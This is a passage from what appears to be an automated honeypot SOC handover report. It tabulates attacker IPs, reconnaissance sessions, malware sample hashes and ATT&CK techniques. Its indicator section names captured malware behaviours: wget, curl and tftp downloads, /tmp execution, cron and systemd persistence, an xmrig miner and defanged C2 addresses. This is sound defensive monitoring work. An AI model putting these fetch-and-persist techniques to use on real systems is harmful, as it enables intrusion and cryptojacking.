| IR-1e52f48f4596 | HIGH | `110.153.50[.]119` | 2026-12-26 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-f2e4508a2c2d | HIGH | `193.47.62[.]153` | 2026-12-26 08:02 | Y | 1 | 0 | `T1078 · T1592` |
| IR-cd45d1a1b90e | HIGH | `8.211.16[.]166` | 2026-12-26 08:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a5c568945ce3 | HIGH | `118.25.139[.]34` | 2026-12-26 08:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b1dfef5b7e4b | HIGH | `47.99.157[.]188` | 2026-12-26 08:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-28c03c6ef6ea | HIGH | `115.190.185[.]243` | 2026-12-26 08:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4cbdcb6d7dc7 | HIGH | `187.141.71[.]166` | 2026-12-26 08:18 | Y | 0 | 0 | `T1078 · T1592` |
_… 206 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `139.19.117[.]129` | **5** | 2026-12-26 03:46 | 2026-12-26 10:40 | 0m | 10 | `T1110.001 · T1592` | 🟢 LOW |
| `139.19.117[.]129` | **3** | 2026-12-26 13:36 | 2026-12-26 16:36 | 0m | 6 | `T1110.001 · T1592` | 🟢 LOW |
| `186.195.16[.]41` | **3** | 2026-12-26 12:37 | 2026-12-26 16:04 | 3m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-26 08:47 | 2026-12-26 10:22 | 0m | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]147` | **2** | 2026-12-26 11:48 | 2026-12-26 12:12 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `193.47.62[.]153` | **2** | 2026-12-26 07:48 | 2026-12-26 08:00 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]228` | **2** | 2026-12-26 09:59 | 2026-12-26 10:33 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `77.239.124[.]157` | **2** | 2026-12-26 09:01 | 2026-12-26 10:19 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-26 05:19 | 2026-12-26 05:21 | 120s | 0 | `T1592` | 🟢 LOW |
| `111.33.71[.]238` | 1 | 2026-12-26 15:30 | 2026-12-26 15:30 | 1s | 0 | `T1592` | 🟢 LOW |
| `120.28.161[.]170` | 1 | 2026-12-26 14:27 | 2026-12-26 14:27 | 18s | 0 | `T1592` | 🟢 LOW |
| `120.48.174[.]193` | 1 | 2026-12-26 13:39 | 2026-12-26 13:41 | 120s | 0 | `T1592` | 🟢 LOW |
| `120.48.177[.]75` | 1 | 2026-12-26 13:32 | 2026-12-26 13:32 | 6s | 0 | `T1592` | 🟢 LOW |
| `121.40.84[.]227` | 1 | 2026-12-26 07:13 | 2026-12-26 07:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `14.103.117[.]84` | 1 | 2026-12-26 16:50 | 2026-12-26 16:52 | 120s | 0 | `T1592` | 🟢 LOW |
| `148.204.85[.]218` | 1 | 2026-12-26 10:59 | 2026-12-26 10:59 | 10s | 0 | `T1592` | 🟢 LOW |
| `151.243.11[.]184` | 1 | 2026-12-26 03:05 | 2026-12-26 03:05 | 3s | 0 | `T1592` | 🟢 LOW |
| `152.32.142[.]138` | 1 | 2026-12-26 15:09 | 2026-12-26 15:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.89.168[.]220` | 1 | 2026-12-26 09:31 | 2026-12-26 09:31 | 0s | 0 | `T1592` | 🟢 LOW |
| `161.35.8[.]0` | 1 | 2026-12-26 16:05 | 2026-12-26 16:06 | 39s | 0 | `T1592` | 🟢 LOW |
| `170.150.156[.]132` | 1 | 2026-12-26 12:36 | 2026-12-26 12:36 | 12s | 0 | `T1592` | 🟢 LOW |
| `172.104.17[.]159` | 1 | 2026-12-26 04:34 | 2026-12-26 04:35 | 31s | 0 | `T1592` | 🟢 LOW |
| `172.239.71[.]239` | 1 | 2026-12-26 09:45 | 2026-12-26 09:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | 1 | 2026-12-26 07:47 | 2026-12-26 07:47 | 9s | 0 | `T1592` | 🟢 LOW |
| `181.43.36[.]116` | 1 | 2026-12-26 08:43 | 2026-12-26 08:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `183.107.31[.]57` | 1 | 2026-12-26 03:53 | 2026-12-26 03:54 | 16s | 0 | `T1592` | 🟢 LOW |
| `184.105.139[.]70` | 1 | 2026-12-26 04:11 | 2026-12-26 04:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.242.226[.]19` | 1 | 2026-12-26 04:46 | 2026-12-26 04:46 | 9s | 0 | `T1592` | 🟢 LOW |
| `185.247.137[.]7` | 1 | 2026-12-26 04:11 | 2026-12-26 04:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-26 04:04 | 2026-12-26 04:04 | 36s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-26 06:12 | 2026-12-26 06:14 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.22.62[.]161` | 1 | 2026-12-26 16:46 | 2026-12-26 16:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `188.172.111[.]178` | 1 | 2026-12-26 05:47 | 2026-12-26 05:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `192.248.150[.]180` | 1 | 2026-12-26 07:07 | 2026-12-26 07:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.104.179[.]200` | 1 | 2026-12-26 14:23 | 2026-12-26 14:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `2.57.122[.]209` | 1 | 2026-12-26 03:44 | 2026-12-26 03:44 | 5s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `20.171.192[.]135` | 1 | 2026-12-26 09:57 | 2026-12-26 09:58 | 9s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-26 04:16 | 2026-12-26 04:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.135[.]14` | 1 | 2026-12-26 04:33 | 2026-12-26 04:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.140[.]186` | 1 | 2026-12-26 05:05 | 2026-12-26 05:05 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.206.155[.]103` | 1 | 2026-12-26 03:56 | 2026-12-26 03:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.115[.]3` | 1 | 2026-12-26 05:20 | 2026-12-26 05:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.58[.]125` | 1 | 2026-12-26 04:08 | 2026-12-26 04:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.237.89[.]18` | 1 | 2026-12-26 11:18 | 2026-12-26 11:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `36.189.253[.]33` | 1 | 2026-12-26 10:11 | 2026-12-26 10:13 | 120s | 0 | `T1592` | 🟢 LOW |
| `45.156.129[.]110` | 1 | 2026-12-26 08:49 | 2026-12-26 08:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.156.129[.]113` | 1 | 2026-12-26 08:49 | 2026-12-26 08:49 | 5s | 0 | `T1592` | 🟢 LOW |
| `45.185.196[.]72` | 1 | 2026-12-26 07:54 | 2026-12-26 07:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.87[.]201` | 1 | 2026-12-26 08:35 | 2026-12-26 08:36 | 31s | 0 | `T1592` | 🟢 LOW |
| `45.79.128[.]205` | 1 | 2026-12-26 07:09 | 2026-12-26 07:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.172.157[.]235` | 1 | 2026-12-26 07:58 | 2026-12-26 07:58 | 13s | 0 | `T1592` | 🟢 LOW |
| `52.146.18[.]135` | 1 | 2026-12-26 15:38 | 2026-12-26 15:38 | 10s | 0 | `T1592` | 🟢 LOW |
| `58.34.100[.]58` | 1 | 2026-12-26 04:35 | 2026-12-26 04:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `59.63.163[.]159` | 1 | 2026-12-26 12:19 | 2026-12-26 12:19 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]2` | 1 | 2026-12-26 03:54 | 2026-12-26 03:54 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.89.160[.]135` | 1 | 2026-12-26 09:30 | 2026-12-26 09:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]80` | 1 | 2026-12-26 04:12 | 2026-12-26 04:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]125` | 1 | 2026-12-26 15:30 | 2026-12-26 15:30 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]130` | 1 | 2026-12-26 15:46 | 2026-12-26 15:46 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]139` | 1 | 2026-12-26 03:42 | 2026-12-26 03:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]193` | 1 | 2026-12-26 03:52 | 2026-12-26 03:52 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]215` | 1 | 2026-12-26 15:47 | 2026-12-26 15:48 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]162` | 1 | 2026-12-26 15:47 | 2026-12-26 15:47 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]180` | 1 | 2026-12-26 03:52 | 2026-12-26 03:52 | 13s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]100` | 1 | 2026-12-26 09:50 | 2026-12-26 09:50 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]122` | 1 | 2026-12-26 03:16 | 2026-12-26 03:16 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]166` | 1 | 2026-12-26 10:49 | 2026-12-26 10:49 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]232` | 1 | 2026-12-26 15:47 | 2026-12-26 15:47 | 4s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]243` | 1 | 2026-12-26 03:49 | 2026-12-26 03:50 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]92` | 1 | 2026-12-26 10:48 | 2026-12-26 10:48 | 1s | 0 | `T1592` | 🟢 LOW |
| `66.228.62[.]150` | 1 | 2026-12-26 09:36 | 2026-12-26 09:36 | 1s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]145` | 1 | 2026-12-26 14:23 | 2026-12-26 14:23 | 8s | 0 | `T1592` | 🟢 LOW |
| `78.128.114[.]118` | 1 | 2026-12-26 08:03 | 2026-12-26 08:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.175.88[.]161` | 1 | 2026-12-26 16:14 | 2026-12-26 16:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `8.137.159[.]210` | 1 | 2026-12-26 03:32 | 2026-12-26 03:32 | 2s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2026-12-26 05:03 | 2026-12-26 05:03 | 10s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]234` | 1 | 2026-12-26 15:06 | 2026-12-26 15:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]69` | 1 | 2026-12-26 14:23 | 2026-12-26 14:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-26 04:39 | 2026-12-26 04:39 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-26 09:13 | 2026-12-26 09:13 | 10s | 0 | `T1592` | 🟢 LOW |
| `86.54.31[.]34` | 1 | 2026-12-26 13:41 | 2026-12-26 13:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]14` | 1 | 2026-12-26 15:01 | 2026-12-26 15:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2026-12-26 07:21 | 2026-12-26 07:22 | 10s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]78` | 1 | 2026-12-26 14:43 | 2026-12-26 14:44 | 9s | 0 | `T1592` | 🟢 LOW |
| `95.71.127[.]158` | 1 | 2026-12-26 03:58 | 2026-12-26 03:58 | 7s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `152.89.168[.]220` | IT | Cinzia Tocci trading as Lumanex Srl | **100** ⚠️ | 50 |
| `165.154.22[.]180` | HK | UCLOUD INFORMATION TECHNOLOGY (HK) LIMITED | **100** ⚠️ | 50 |
| `129.121.98[.]14` | US | Oso Grande IP Services, LLC | **100** ⚠️ | 20 |
| `186.22.62[.]161` | AR | Telecentro S.A. | **100** ⚠️ | 2 |
| `8.130.215[.]252` | CN | Aliyun Computing Co.LTD | **100** ⚠️ | 1 |
| `183.107.31[.]57` | KR | Korea Telecom | **100** ⚠️ | 0 |
| `47.236.62[.]181` | SG | Alibaba Cloud LLC | **100** ⚠️ | 12 |
| `47.117.149[.]101` | CN | Aliyun Computing Co., LTD | **100** ⚠️ | 0 |
| `134.209.193[.]165` | NL | DigitalOcean, LLC | **100** ⚠️ | 50 |
| `172.239.71[.]239` | US | Linode | **100** ⚠️ | 50 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 358 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 335 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 112 |
| [T1110.001](https://attack.mitre.org/techniques/T1110/001) | 17 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 10 |

---

## 🔕 False Positive Summary (33 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 14 |
| AbuseIPDB score 13 below threshold 25 | 1 |
| AbuseIPDB score 15 below threshold 25 | 1 |
| AbuseIPDB score 20 below threshold 25 | 1 |
| AbuseIPDB score 23 below threshold 25 | 1 |
| AbuseIPDB score 6 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 14 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 462 cases |
| Tool 34  | Credential Extractor        | ✅ 3626 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 22 fingerprints |
| Tool 36  | Command Clustering          | ✅ 129 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 280 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 33 filtered (7.1%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 91 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 39 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 331 priority case(s) shown individually · 85 recon entry/entries in table (8 group(s) consolidating 21 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
| CIS-3 | Data Protection | ACTIVE | R2 archive encrypted at rest — thirha-raw-archive |
